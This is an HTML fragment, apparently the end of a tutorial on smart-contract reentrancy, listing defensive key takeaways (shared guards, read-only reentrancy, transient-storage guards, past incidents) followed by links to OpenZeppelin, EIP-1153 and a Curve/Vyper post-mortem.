  <li>Cross-function and cross-contract reentrancy can bypass per-function locks — use a shared reentrancy guard across all functions that share state.</li>
  <li>Read-only reentrancy attacks exploit inconsistent state during ETH callbacks — protocols that use other protocols as oracles must account for this.</li>
  <li>The DAO hack ($60M in 2016) and Curve/Vyper vulnerability ($70M in 2023) demonstrate that reentrancy remains relevant across Solidity versions and compiler changes.</li>
  <li>Post-Cancun transient storage (<code>tstore</code>/<code>tload</code>) enables cheaper reentrancy guards (100 gas vs 20,000 gas) that auto-clear at transaction end.</li>
</ul>

<div class="resources">
  <a href="https://docs.openzeppelin.com/contracts/5.x/api/security#ReentrancyGuard" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4D8;</div>
    <div class="resource-content"><div class="resource-type">Documentation</div><div class="resource-title">OpenZeppelin ReentrancyGuard Documentation</div></div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://eips.ethereum.org/EIPS/eip-1153" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4C4;</div>
    <div class="resource-content"><div class="resource-type">EIP</div><div class="resource-title">EIP-1153 — Transient Storage Opcodes</div></div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://blog.openzeppelin.com/curve-vyper-vulnerability" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4F0;</div>
    <div class="resource-content"><div class="resource-type">Post-Mortem</div><div class="resource-title">Curve/Vyper Reentrancy Vulnerability — OZ Analysis</div></div>
    <span class="resource-arrow">→</span>
  </a>
</div>
